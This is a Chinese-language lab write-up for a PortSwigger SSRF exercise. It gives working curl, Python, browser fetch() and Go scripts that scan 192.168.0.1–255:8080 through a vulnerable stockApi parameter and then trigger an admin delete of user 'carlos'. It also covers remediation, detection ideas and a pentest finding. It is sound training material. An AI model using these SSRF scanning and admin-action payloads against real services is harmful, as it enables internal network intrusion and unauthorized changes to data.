# PortSwigger SSRF Lab 02：內網服務發現、多工具解法與完整攻擊邏輯鏈

> Lab：[Basic SSRF against another back-end system](https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system)  
> 難度：Apprentice｜CWE-918｜版本：2026-11-23  
> **本次實測結果**：`192.168.0.190:8080/admin` 回傳 `200` 與管理介面 HTML；向刪除端點送出請求後回傳 `302`，PortSwigger 頁面確認 `Solved`。  
> **授權範圍**：只對你自己啟動的 Academy Lab，且僅對題目明示的 `192.168.0.1–255:8080` 測試。不要把別人的網站當代理掃描器，也不要掃描與題目無關的網段。  
> 註：`192.168.0.190` 只對本次已完成的 Lab Instance 有效；重開新 Instance 時目標可能改變。

## 0. 這題先不要死背 Payload

上一題：

```text
外部使用者 --(stockApi)--> Web App --(HTTP)--> localhost/admin
```

這一題：

```text
外部使用者 --(stockApi)--> Web App --(HTTP)--> 192.168.0.X:8080/admin
                                           X = 未知，需要探索
```

**相同點：** 攻擊者能控制後端 HTTP Client 的請求目的地。  
**新增難度：** 不知道哪一台內部主機有管理介面，必須先進行 **內網服務發現**，再針對有效主機驗證管理操作。

這不是從你的 Mac 直接掃描內網，而是對 Academy Stock API 送出多個請求，**由網站後端代為發出內部 HTTP 請求**。

---

## 1. 核心概念與系統模型

### 1.1 SSRF 是什麼？

**Server-Side Request Forgery（SSRF）**：不可信輸入影響伺服器端請求目的地，使應用程式對原本未預期的位址發送請求。

這題的重點不在破解密碼、不在取得 Shell，也不是瀏覽器 CORS Bypass，而是**借用後端原有的網路可達性**。

### 1.2 完整的兩段 HTTP Request

```mermaid
sequenceDiagram
    autonumber
    participant U as Browser / curl / Python / ZAP
    participant W as Academy Web App: /product/stock
    participant N as Internal 192.168.0.X:8080
    U->>W: POST /product/stock (stockApi=http://192.168.0.1:8080/admin)
    W->>N: GET /admin（X=1）
    N-->>W: 失敗 / 非 Admin 回應
    W-->>U: 例如 500
    Note over U,W: 在題目授權範圍內，X 逐步替換為 1..255
    U->>W: POST /product/stock (X=190)
    W->>N: GET http://192.168.0.190:8080/admin
    N-->>W: 200 + Admin HTML
    W-->>U: 200 + Admin HTML
    U->>W: POST /product/stock (stockApi=.../delete?username=carlos)
    W->>N: GET /admin/delete?username=carlos
    N-->>W: Redirect / Admin
    W-->>U: 302 Location: http://192.168.0.190:8080/admin
```

圖中的 HTTP Method 是本題行為所符合的示意；**沒有閱讀 PortSwigger 私有後端程式碼，不應假稱知道其原始碼實作**。

### 1.3 Source / Sink / Boundary / Impact

| 面向 | 對應 |
|---|---|
| Entry point | `POST /product/stock` |
| Source（使用者控制） | Form body 的 `stockApi` |
| Sink（危險動作） | 後端 HTTP Client 對 `stockApi` URL 發送網路請求 |
| Trust boundary | 外部使用者輸入 → 內部 `192.168.0.X:8080` 網路 |
| Discovery | 替換 `X=1–255`，比較外層 Response |
| Information disclosure | 透過 Stock API 取得 Admin HTML |
| Unauthorized action | 利用管理操作 URL 刪除 Lab 指定的 `carlos` |
| Final verification | 題目頁面的 `Solved` |

### 1.4 為何 `192.168.0.X` 不能直接從你的 Mac 瀏覽？

- `192.168.0.0/24` 屬於 RFC 1918 私有位址範圍。
- 你的 Mac 即使自己的 Wi-Fi 使用相似的 IP，也**不是同一個內部網路**。
- Stock API 在 PortSwigger Lab 的後端網路中執行，具備特定內部路由。
- 將內層 URL 當成 `curl` 的直接目的地，只會嘗試從**你的 Mac** 連線，並不是題目的解法。
- 你應該把外層 HTTP POST 送給 Academy Host，再把內部 URL 放在 `stockApi`。

## 2. 從正常庫存查詢推導漏洞

### 2.1 正常功能

```http
POST /product/stock HTTP/1.1
Host: <YOUR-LAB-ID>.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http%3A%2F%2Finventory.example.internal%2Fcheck%3FproductId%3D2
```

`inventory.example.internal` 是純示意名稱，不是官方 Lab 的真實目的地。

正常業務流程：

1. 商品頁面點「Check stock」。
2. Browser 送出 `POST /product/stock`。
3. 後端從 `stockApi` 取出 URL。
4. 後端向該 URL 取得庫存資訊。
5. 後端將結果回傳 Browser。

若後端沒有強制限制目的地主機，`stockApi` 就成了可控制的伺服器端 Request Destination。

### 2.2 攻擊輸入

```http
POST /product/stock HTTP/1.1
Host: <YOUR-LAB-ID>.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http%3A%2F%2F192.168.0.1%3A8080%2Fadmin
```

這裡 URL Encoding 只是標準表單編碼，不是繞過技巧；使用 `curl --data-urlencode` 或 Python `requests.post(data=...)` 可以自動處理。

## 3. 完整攻擊鏈：先發現，再確認，再利用

```mermaid
flowchart TD
    A[觀察 Check stock 功能] --> B[找到 POST /product/stock]
    B --> C[確認可控制 stockApi URL]
    C --> D[在題目指定範圍枚舉 X = 1..255]
    D --> E[比較 Status / Length / Response]
    E --> F{是否發現真正 Admin HTML?}
    F -- 否 --> D
    F -- 是 --> G[記錄內部 Admin IP / Port]
    G --> H[取得 HTML 內提供的 delete URL]
    H --> I[透過 Stock API 發出該 URL]
    I --> J[觀察 302 / 管理頁變化]
    J --> K{Lab 顯示 Solved?}
    K -- 是 --> L[完成且保存去敏證據]
    K -- 否 --> M[核對 Session / URL / 請求方法 / 回應]
```

### 3.1 為什麼不能只檢查 `response.status === 200`？

你看到的 Status 通常是**外層** `/product/stock` 回給使用者的狀態，並非直接的內部 TCP 連線狀態。這個 Lab 恰好把成功取回 Admin HTML 的結果以 `200` 表現，但其他應用程式可能包裝錯誤、回傳 JSON 或使用不同狀態碼。

| 可見訊號 | 在本次 Lab 的意義 | 是否足以判定成功 |
|---|---|---|
| `500` + Length 約 2581 | 常見的錯誤回應 | 否；也不代表 Host 一定不存在 |
| `200` + Length 約 3378 | 候選異常回應 | 否；需檢查 HTML |
| Response 包含 `Users`、`carlos`、`/admin/delete` | 強烈證明取得 Admin HTML | 是，對「服務辨識」而言 |
| `302 Location: .../admin` | 表示服務回傳重新導向 | 否；操作是否成功仍需確認 |
| Academy 顯示 `Solved` | Lab 判定指定目標達成 | 是，對本題最終驗收而言 |

### 3.2 為什麼本次 `192.168.0.190` 特別重要？

這個值**不是預設管理 IP**。它是當次 Lab 實際測得：

```text
192.168.0.190:8080/admin
HTTP 200
Response Length 3378
HTML 包含 Users / wiener / carlos / delete link
```

與先前許多候選的 `500 / Length 2581` 相比，既有狀態碼差異，也有回應內容差異。

### 3.3 最終操作與 302

你送出的外層 Request Body：

```text
stockApi=http://192.168.0.190:8080/admin/delete?username=carlos
```

你看到的 Response：

```http
HTTP/2 302 Found
Location: http://192.168.0.190:8080/admin
Content-Length: 0
```

這**不是**代表「Chrome 已直接連上 `192.168.0.190`」。這是 Stock API 對外回傳的 Redirect Header；最終成功由題目頁面顯示 **Solved** 佐證。不要在不了解網路邊界時盲目 Follow redirect 到該私有 IP。

---

## 4. 不使用 Burp 的解法 A：curl（先理解 HTTP）

**成本：US$0；只用 Terminal。**

### 4.1 準備 Academy Domain 與自己的 Lab Cookie

在 macOS Terminal：

```bash
# 改成「你目前執行中的」Academy Lab URL；不要直接沿用已失效的舊 Instance
export LAB_BASE='https://<YOUR-LAB-ID>.web-security-academy.net'

# 如果 Lab 對此請求需要 Session，從你自己的瀏覽器取得；不要把這值貼到 GitHub
export LAB_SESSION='<YOUR_SESSION_VALUE>'
```

> 此處 `<...>` 是要替換的佔位符。若測試時沒有必要 Cookie，可以移除下一段 `-b` 參數。

### 4.2 測試單一候選 IP

```bash
curl --silent --show-error \
  --max-time 12 \
  -i \
  -X POST "${LAB_BASE}/product/stock" \
  -b "session=${LAB_SESSION}" \
  --data-urlencode 'stockApi=http://192.168.0.1:8080/admin'
```

指令解釋：

| 選項 | 用途 |
|---|---|
| `-i` | 顯示 HTTP Response Header + Body |
| `--silent --show-error` | 保留錯誤但不輸出進度條 |
| `--max-time 12` | 單次請求最多 12 秒，避免長時間掛住 |
| `-X POST` | 使用商品 Stock API 的 HTTP Method |
| `-b` | 帶上自己 Lab 的 Session Cookie（若需要） |
| `--data-urlencode` | 表單編碼 `stockApi` 值 |

**此處 curl 連的主機始終是 `${LAB_BASE}`，不是 `192.168.0.1`。**

### 4.3 對指定範圍做序列探測

以下範例刻意採取**逐筆、無並行、具逾時限制**的方式，僅用於題目允許的網段：

```bash
mkdir -p ssrf_lab_responses

for i in $(seq 1 255); do
  result_file="ssrf_lab_responses/ip_${i}.txt"

  code=$(curl --silent --show-error \
    --connect-timeout 4 --max-time 12 \
    --output "$result_file" \
    --write-out '%{http_code}' \
    -X POST "${LAB_BASE}/product/stock" \
    -b "session=${LAB_SESSION}" \
    --data-urlencode "stockApi=http://192.168.0.${i}:8080/admin")

  bytes=$(wc -c < "$result_file" | tr -d ' ')
  printf '%3s | %s | %s bytes\n' "$i" "$code" "$bytes"

  if [ "$code" = '200' ] && grep -qi 'delete?username=carlos' "$result_file"; then
    echo "[FOUND] Possible admin at 192.168.0.${i}:8080"
    break
  fi

  sleep 0.2
done
```

- 若所有失敗是 `500`，不要立刻認定路徑格式正確；先檢查 Response 內有沒有 App 的錯誤訊息。
- 出現 `000` 代表 curl 沒收到有效 HTTP Status（例如連線失敗），與 App 回傳的 `500` 不同。
- 此腳本的 `Content-Length`/連線設定由 curl 管理。
- `grep` 是簡單篩選；正式分析仍應檢查完整 HTML。

### 4.4 對已驗證的管理 IP 送出題目指定操作

**此步會對實驗中的使用者資料做狀態修改，因此先確認你仍在自己的官方 Lab Instance，且內部 IP 已由當次結果確定。**

```bash
export ADMIN_IP='192.168.0.190'  # 本次 Lab 的驗證結果；其他 Instance 先重新確認

# 不加 -L：保留 302，不自動跟隨 redirect
curl --silent --show-error -i \
  --max-time 12 \
  -X POST "${LAB_BASE}/product/stock" \
  -b "session=${LAB_SESSION}" \
  --data-urlencode "stockApi=http://${ADMIN_IP}:8080/admin/delete?username=carlos"
```

結果可能包含 `302 Location: .../admin`。**一定要回官方 Lab 頁面確認 Solved**。

---
## 5. 不使用 Burp 的解法 B：Python requests（量化與重現）

**成本：US$0。** Python 有利於記錄掃描結果、保留證據與撰寫技術報告。

### 5.1 安裝

```bash
python3 -m venv .venv
source .venv/bin/activate
pip install requests
```

### 5.2 可重現的序列掃描腳本

把下列程式儲存為 `ssrf_lab_scan.py`：

```python
#!/usr/bin/env python3
"""Only for the authorized PortSwigger SSRF backend-system lab."""
import argparse
import csv
import os
import re
import time
from urllib.parse import urlparse

import requests


def validate_lab_base(base: str) -> str:
    parsed = urlparse(base)
    if (parsed.scheme != "https" or not parsed.hostname or
            not parsed.hostname.endswith(".web-security-academy.net")):
        raise SystemExit("Use your own HTTPS PortSwigger Academy Lab URL")
    return base.rstrip("/")


def main():
    parser = argparse.ArgumentParser(description="Authorized SSRF Lab scanner")
    parser.add_argument("--base", required=True,
                        help="https://<LAB-ID>.web-security-academy.net")
    parser.add_argument("--delay", type=float, default=0.2)
    parser.add_argument("--output", default="ssrf_scan_results.csv")
    args = parser.parse_args()

    base = validate_lab_base(args.base)
    session = requests.Session()
    session_cookie = os.environ.get("LAB_SESSION", "")
    if session_cookie:
        session.cookies.set("session", session_cookie)

    records = []
    matches = []
    endpoint = f"{base}/product/stock"

    # Deliberately restricted to the exact range stated by this lab.
    for octet in range(1, 256):
        target = f"http://192.168.0.{octet}:8080/admin"
        started = time.monotonic()
        status = None
        size = 0
        error = ""
        admin_found = False

        try:
            response = session.post(
                endpoint,
                data={"stockApi": target},
                timeout=(4, 12),
                allow_redirects=False,
            )
            status = response.status_code
            html = response.text
            size = len(response.content)

            # Candidate must be HTTP 200 AND contain an admin-action marker.
            admin_found = (status == 200 and
                           bool(re.search(r"/admin/delete\?username=carlos", html, re.I)))
            if admin_found:
                matches.append(target)
        except requests.RequestException as exc:
            error = type(exc).__name__ + ": " + str(exc)[:120]

        duration = round(time.monotonic() - started, 3)
        records.append({
            "ip": f"192.168.0.{octet}",
            "status": status,
            "response_bytes": size,
            "elapsed_seconds": duration,
            "admin_marker_found": admin_found,
            "error": error,
        })

        print(f"{octet:3d} | status={str(status):>4} | "
              f"bytes={size:>5} | admin={admin_found} | {error}")
        if admin_found:
            print(f"[FOUND] {target}")
            break  # One verified target is sufficient for this Lab.

        time.sleep(max(args.delay, 0.0))

    with open(args.output, "w", encoding="utf-8", newline="") as fh:
        writer = csv.DictWriter(fh, fieldnames=records[0].keys())
        writer.writeheader()
        writer.writerows(records)

    if matches:
        print("\nVerified candidate(s):", ", ".join(matches))
    else:
        print("\nNo admin interface confirmed in the tested candidates.")
    print("CSV saved:", args.output)


if __name__ == "__main__":
    main()
```

執行：

```bash
export LAB_SESSION='<YOUR_SESSION_VALUE>'  # 若需要
python3 ssrf_lab_scan.py \
  --base 'https://<YOUR-LAB-ID>.web-security-academy.net' \
  --delay 0.2 \
  --output ssrf_scan_results.csv
```

**重點：**

- 一次只發送一筆請求，避免不必要的高併發。
- `allow_redirects=False`：可以辨識原始 302，而不會自動跟隨到內部位址。
- `requests.post(data={...})`：自動做表單編碼。
- `admin_marker_found`：同時檢查 `200` 與 HTML 特徵；是 Lab 專用判斷，不是通用 SSRF 掃描器。
- `CSV` 不記錄 Session Cookie 或原始敏感 HTML，方便去敏後保存成果。
- `matches` 只能證明取得符合條件的 Admin HTML，不能替代最終 Solved 驗證。

### 5.3 完成後手動驗證最後操作（Python）

確認自己啟動的官方 Lab、並確認 Admin IP 是當前 Instance 的掃描結果後：

```python
import os
import requests

base = "https://<YOUR-LAB-ID>.web-security-academy.net"
admin_ip = "192.168.0.190"  # Replace with result from YOUR current Lab.

s = requests.Session()
if os.environ.get("LAB_SESSION"):
    s.cookies.set("session", os.environ["LAB_SESSION"])

r = s.post(
    f"{base}/product/stock",
    data={"stockApi": f"http://{admin_ip}:8080/admin/delete?username=carlos"},
    timeout=(4, 12),
    allow_redirects=False,
)
print("status:", r.status_code)
print("location:", r.headers.get("Location"))
print("body preview:", r.text[:300])
```

> 此操作會更動 Lab 的帳戶狀態；不要對非 Lab 網站使用。最後仍由 Academy 的 `Solved` 狀態完成驗收。

---

## 6. 不使用 Burp 的解法 C：Browser DevTools `fetch()`

適合已經熟悉 JavaScript 的開發者做概念練習，但**不一定是最可靠的批次掃描方案**。你之前碰到 Chrome `net::ERR_HTTP2_PROTOCOL_ERROR`，代表 Browser 沒有取得有效的外層 HTTP Response，不能直接解讀為每台內部主機都不存在。

在**新 Lab 自己的頁面**打開 Chrome DevTools Console（同源）：

```javascript
(async () => {
  const results = [];

  // Only the range explicitly assigned by the current PortSwigger lab.
  for (let i = 1; i <= 255; i++) {
    const target = `http://192.168.0.${i}:8080/admin`;

    try {
      const response = await fetch('/product/stock', {
        method: 'POST',
        headers: {'Content-Type': 'application/x-www-form-urlencoded'},
        credentials: 'include',
        body: new URLSearchParams({stockApi: target}),
        redirect: 'manual'
      });

      const text = await response.text();
      const possibleAdmin = response.status === 200 &&
        /admin\/delete\?username=carlos/i.test(text);

      const item = {
        ip: i,
        status: response.status,
        length: text.length,
        possibleAdmin
      };
      results.push(item);
      console.log(item);

      if (possibleAdmin) {
        console.log('[FOUND]', target);
        break;
      }
    } catch (error) {
      const item = {ip: i, status: null, error: error.message};
      results.push(item);
      console.warn(item);
    }

    await new Promise(resolve => setTimeout(resolve, 200));
  }

  console.table(results);
})();
```

### 6.1 你之前遇到的四個 JavaScript 問題

| 錯誤 | 正確觀念 |
|---|---|
| `.then(...)` 前面多了 `;` | Promise Chain 不應在 `fetch()` 後過早結束語句 |
| `"http://192”.168...` | 混用雙引號、智慧引號和反引號會造成語法錯誤 |
| `${I}` | `i` 與 `I` 大小寫不同，使用 Template Literal 時要一致 |
| `i <= 256` | IPv4 最後一段的範圍是 `0–255`；此 Lab 明定掃描 `1–255` |

此外：

- `await fetch()` 只能表示 Browser 收到外層結果，不代表內層請求一定成功。
- 在 `redirect: 'manual'` 下，瀏覽器的 Fetch API 可能回傳 `opaqueredirect`，無法像 curl / Python 一樣直接讀取某些 302 細節。
- 如果大量出現 `ERR_HTTP2_PROTOCOL_ERROR`，應改用 curl、Python 或 GUI 代理工具確認，以免把網路／Browser 行為誤判為內網主機結果。
- 瀏覽器 Console 的 `Promise {<pending>}` 本身不是錯誤，最終 `fulfilled: undefined` 也不代表網路成功或失敗。

---
## 7. 不使用 Burp 的解法 D：OWASP ZAP（圖形化免費替代工具）

ZAP 是免費、開源的 Web App Security Testing Proxy，可以執行與 Burp 類似的 HTTP 攔截、手動重送與 Fuzzing。官方文檔：[ZAP Getting Started](https://www.zaproxy.org/docs/desktop/start/)、[Fuzzer](https://www.zaproxy.org/docs/desktop/addons/fuzzer/)、[Manual Request Editor](https://www.zaproxy.org/docs/desktop/addons/requester/dialogs/)。

**對應流程（UI 名稱可能依版本略有不同）：**

1. 開啟 ZAP；使用 ZAP 提供的瀏覽器／代理設定，以官方 Lab URL 進行請求。
2. 在 History 中找到 `POST /product/stock`。
3. 使用 **Manual Request Editor / Requester** 先確認單一 Request 能正常回應。
4. 選取 `stockApi` URL 中 IP 最後的 `1`，用 **Fuzz** 功能對該位置批次插入數字 Payload。
5. 準備 `1–255` 的數字清單或相應的數值生成方式；限制請求速度。
6. 按 Response Status / Length / Body 比較，找 Admin HTML。
7. 回 Request Editor，以找到的內部 IP 驗證官方指定操作。

**與 Burp 比較：**

| 面向 | Burp Community | OWASP ZAP |
|---|---|---|
| 價格 | 免費，Intruder 有節流 | 免費、開源 |
| HTTP Proxy / History | 有 | 有 |
| 手動 Request Editor | Repeater | Manual Request Editor / Requester |
| 批次 Fuzz | Intruder | Fuzzer |
| 內容教材搭配 | PortSwigger Academy 官方教學最直接 | 適合建立跨工具能力 |

對這題而言，**Python 或 curl 更適合訓練 HTTP 邏輯；Burp 和 ZAP 更適合比較原始封包與回應**。

---

## 8. 如果要用 Go 自己做一個受控測試工具，原理是什麼？

你具備 Go 後端經驗，所以可以把這題視為「把 HTTP Client 跟資料收集寫成一個小程式」。以下只示範**單一測試請求**，不寫成任意網段掃描器。

```go
package main

import (
    "fmt"
    "io"
    "net/http"
    "net/url"
    "strings"
    "time"
)

func main() {
    lab := "https://<YOUR-LAB-ID>.web-security-academy.net"
    target := "http://192.168.0.190:8080/admin" // current Lab only

    values := url.Values{}
    values.Set("stockApi", target)
    req, err := http.NewRequest(http.MethodPost,
        lab+"/product/stock", strings.NewReader(values.Encode()))
    if err != nil { panic(err) }
    req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
    // Add an authorized Lab session cookie only if required.

    client := &http.Client{
        Timeout: 12 * time.Second,
        CheckRedirect: func(req *http.Request, via []*http.Request) error {
            return http.ErrUseLastResponse
        },
    }
    resp, err := client.Do(req)
    if err != nil { panic(err) }
    defer resp.Body.Close()
    body, err := io.ReadAll(io.LimitReader(resp.Body, 32*1024))
    if err != nil { panic(err) }

    fmt.Println("HTTP:", resp.Status)
    fmt.Println("Location:", resp.Header.Get("Location"))
    fmt.Println(string(body))
}
```

Go 的 `url.Values.Encode()` 與 Python `requests.post(data=...)`、JavaScript `URLSearchParams` 扮演的是同一個角色：**把使用者設定的目標 URL 編碼成外層表單資料**。

## 9. 安全工程視角：如何防禦這個根本問題？

### 9.1 原因不是「管理 URL 被猜到」

真正原因是：不可信任的 `stockApi` 被拿去控制**伺服器端請求目的地**，而後端又能存取不應由外部控制的內部 Admin Service。

### 9.2 分層防護

1. **移除任意 URL 輸入**：使用者只傳 `productId` / `storeId`，後端決定固定的 Inventory Service。
2. **Allowlist + URL 驗證**：若必須允許指定目的地，限制 scheme、host、port，並對實際解析的 IP 做驗證。
3. **DNS / Redirect 防護**：避免 DNS Rebinding、解析前後不一致、跳轉到 Loopback／Private／Link-local IP。
4. **Egress Filtering**：應用服務網路層只允許必要的目的地，避免任意連線內部管理服務。
5. **獨立 Admin Authentication & Authorization**：管理端點不能因為流量來自內網或本機就自動信任。
6. **稽核與偵測**：記錄來源 Request ID、目的地主機、解析後 IP、內層請求成敗及敏感操作事件（避免儲存敏感資料）。

**注意**：只把刪除端點從 `GET` 改為 `POST`，不足以修復 SSRF；但使用 GET 做狀態變更本身也是應改善的設計。

### 9.3 Purple Team 延伸

| 偵測資料來源 | 可以觀察什麼 | 侷限 |
|---|---|---|
| Stock API Application Log | 同一個帳戶連續查詢多個內部 IP | 不一定有記錄 stockApi |
| Server HTTP Client Telemetry | 對 Private IP 的異常目的地請求 | 需要 instrument HTTP Client |
| Egress Policy / Firewall | App 服務向管理網段連線 | Loopback / 同主機內可能看不到 |
| Admin Audit Log | `carlos` 被刪除 | 需要帶上 Request/Trace ID 才容易關聯 |
| SIEM | 多次 `500` 夾雜單次 `200`，之後接刪除操作 | 只靠 HTTP Status 會誤判 |

可以在自己的 OWASP Juice Shop / crAPI / 自建 Go API Lab 中實作 SSRF 偵測，不需要對 Academy 以外的資源測試。

## 10. 本次實際證據與個人 Pentest Report

| Evidence ID | 來源 | 觀察 | 結論 |
|---|---|---|---|
| E-01 | Intruder Results | `Payload=190`, `Status=200`, `Length=3378` | 找到候選內部服務 |
| E-02 | Response HTML | `Users`、`wiener`、`carlos`，以及刪除連結 | 管理介面已成功讀取 |
| E-03 | Repeater Request | `stockApi=http://192.168.0.190:8080/admin/delete?username=carlos` | 透過後端送出指定管理操作 |
| E-04 | Repeater Response | `HTTP/2 302 Found`, `Location: http://192.168.0.190:8080/admin` | 重新導向回管理介面 |
| E-05 | Academy Lab Screenshot | `Solved` | 官方驗證本題已完成 |

### 10.1 可複製的英文 Finding 摘要

> **Finding:** Server-Side Request Forgery Enables Internal Administration Access (CWE-918)  
> **Affected Endpoint:** `POST /product/stock`  
> **Affected Parameter:** `stockApi`  
> **Description:** The application accepted an attacker-controlled URL and fetched it from the server-side network context. Within the authorized lab environment, changing the last octet of an internal address revealed an administration service on TCP/8080. The application returned its HTML and permitted a privileged action through a server-side request.  
> **Evidence:** HTTP 200 with administrator HTML; subsequent request received HTTP 302; the official lab verified completion.  
> **Root Cause:** Insufficient server-side destination validation, coupled with an internal service reachable from the vulnerable application.  
> **Remediation:** Replace arbitrary URL input with fixed service endpoints, restrict network egress, validate resolved destination addresses and redirects, and enforce independent authorization on management operations.

### 10.2 量化學習成果（你的 2027 紅隊計畫適用）

```yaml
lab_name: Basic SSRF against another back-end system
academy_category: SSRF
difficulty: Apprentice
status: Solved
manual_http_analysis: true
internal_service_discovery: true
verified_admin_ip_this_instance: 192.168.0.190
verified_admin_port: 8080
external_status_on_discovery: 200
response_length_on_discovery: 3378
external_status_on_action: 302
observed_lab_success: true
tools_used_in_original_solution:
  - Burp Intruder
  - Burp Repeater
alternate_methods_studied:
  - curl
  - Python requests
  - Browser fetch
  - OWASP ZAP
  - Go net/http
notes: "Alternate methods are learning examples, not claimed as executed evidence."
```

特別要區分 **實際用過的工具** 與 **只閱讀過的替代方案**，不要在履歷或 README 中把未執行的程式當作已完成實驗。

## 11. 知識自測：不看答案試著解釋

1. `stockApi` 讓你控制的是「外層 Request」還是「後端要訪問的目的地」？
2. 為什麼 `192.168.0.190` 不是你的 Mac 本機找到的網路主機？
3. 這題的掃描不是一般的 Port Scan，與 Nmap 從本機送封包有什麼不同？
4. `200`、`500`、`302` 各自可以／不能證明什麼？
5. 為什麼 HTML 的 `/admin/delete?username=carlos` 是攻擊鏈上的關鍵證據？
6. Python `allow_redirects=False` 與 curl 不加 `-L` 的目的為何？
7. 若要一次修補 `stockApi` 的設計，最好的優先措施是什麼？
8. 如果管理端點獨立要求有效的管理員 Session，這條攻擊鏈會受到什麼影響？

<details>
<summary>參考解答</summary>

1. 後端 HTTP Client 的目的地；外層仍是對 Stock API 發送 POST。
2. 連線由 PortSwigger Lab 後端發出，內網路由不屬於你的 Mac。
3. 本題是 Application-layer 的 SSRF HTTP 探測；本機 Nmap 直接對目的地主機發送探測封包。
4. 200 要再看 HTML；500 不能證明目標不存在；302 是 Redirect 而非業務成功保證。
5. 它揭示了已授權 Lab 所要求的管理操作端點，讓第二次後端請求可以完成任務。
6. 保留初始回應、避免自動跟隨到私有 IP。
7. 不接受任意 URL，改用固定庫存服務與必要業務參數。
8. SSRF 仍可能存在，但這次未授權刪除可能無法完成，顯示 Defense in Depth 的價值。

</details>

## 12. 官方參考（2026-11-23 查核）

- [PortSwigger Lab — Basic SSRF against another back-end system](https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system)
- [PortSwigger — SSRF concepts](https://portswigger.net/web-security/ssrf)
- [PortSwigger — Testing for SSRF with Burp](https://portswigger.net/burp/documentation/desktop/testing-workflow/vulnerabilities/ssrf/testing-for-ssrf)
- [OWASP ZAP — Getting started](https://www.zaproxy.org/docs/desktop/start/)
- [OWASP ZAP — Fuzzer](https://www.zaproxy.org/docs/desktop/addons/fuzzer/)
- [OWASP ZAP — Manual Request Editor](https://www.zaproxy.org/docs/desktop/addons/requester/dialogs/)
- [Python requests documentation](https://requests.readthedocs.io/en/latest/)
- [curl documentation](https://curl.se/docs/)

---

## 最後的核心結論

**這個 Lab 的價值不在於背出 `192.168.0.190`，而是掌握一個可以重現的推理鏈：**

`不可信輸入 → 控制 Stock API 的後端 Request → 在指定範圍枚舉內部服務 → 以 Response 差異辨識管理介面 → 由後端觸發管理操作 → 使用獨立證據驗證結果。`

只要理解這條鏈，改用 **Burp、curl、Python、JavaScript、Go 或 OWASP ZAP**，攻擊原理都不會改變；改變的只是發送與分析外層 HTTP Request 的工具。
